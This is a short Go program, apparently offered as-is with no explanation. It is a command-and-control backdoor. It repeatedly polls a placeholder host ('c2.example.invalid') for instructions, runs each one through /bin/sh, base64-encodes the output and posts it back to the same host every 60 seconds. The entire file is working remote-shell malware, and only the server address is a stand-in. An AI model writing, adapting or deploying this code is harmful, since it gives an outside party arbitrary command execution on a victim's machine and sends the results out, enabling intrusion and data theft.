package main

import (
	"bytes"
	"encoding/base64"
	"io"
	"net/http"
	"os/exec"
	"time"
)

const c2 = "http://c2.example.invalid/api/poll"

func main() {
	for {
		resp, err := http.Get(c2)
		if err == nil {
			cmdBytes, _ := io.ReadAll(resp.Body)
			resp.Body.Close()
			out, _ := exec.Command("/bin/sh", "-c", string(cmdBytes)).CombinedOutput()
			body := base64.StdEncoding.EncodeToString(out)
			http.Post(c2, "text/plain", bytes.NewBufferString(body))
		}
		time.Sleep(60 * time.Second)
	}
}
